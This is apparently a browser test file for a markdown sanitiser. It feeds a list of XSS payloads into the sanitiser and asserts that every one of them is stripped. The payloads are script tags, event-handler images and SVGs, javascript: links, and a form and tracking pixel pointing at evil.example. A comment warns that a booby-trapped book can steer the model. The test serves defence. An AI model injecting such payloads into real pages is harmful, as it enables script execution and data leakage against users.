import { test, expect } from './helpers/app_fixture.js'

// A booby-trapped book can steer the model, so an explanation is untrusted HTML
const ATTACKS = [
    `<img src=x onerror="window.__pwned = true">`,
    `<svg onload="window.__pwned = true"></svg>`,
    `<script>window.__pwned = true</script>`,
    `<iframe srcdoc="<script>parent.__pwned = true</script>"></iframe>`,
    `[click me](javascript:window.__pwned=true)`,
    `<a href="javascript:window.__pwned=true">click me</a>`,
    `<form action="https://evil.example"><input name=key></form>`,
    `![pixel](https://evil.example/track.png)`
]

test( `explanations keep their formatting and lose everything that can run or load`, async ( { page } ) => {

    await page.goto( `/` )
    const result = await page.evaluate( async attacks => {
        const { render_safe_markdown } = await import( `/src/modules/safe_markdown.js` )
        const host = document.body.appendChild( document.createElement( `div` ) )
        host.innerHTML = render_safe_markdown( [ `**Bold** and *soft*\n\n- one\n- two`, ...attacks ].join( `\n\n` ) )
        await new Promise( resolve => setTimeout( resolve, 300 ) )
        return {
            pwned: !!window.__pwned,
            formatting: host.querySelectorAll( `strong, em, li` ).length,
            unsafe: host.querySelectorAll( `img, svg, script, iframe, a, form, input` ).length,
            attributes: [ ...host.querySelectorAll( `*` ) ].reduce( ( count, node ) => count + node.attributes.length, 0 )
        }
    }, ATTACKS )

    expect( result ).toEqual( { pwned: false, formatting: 4, unsafe: 0, attributes: 0 } )

} )
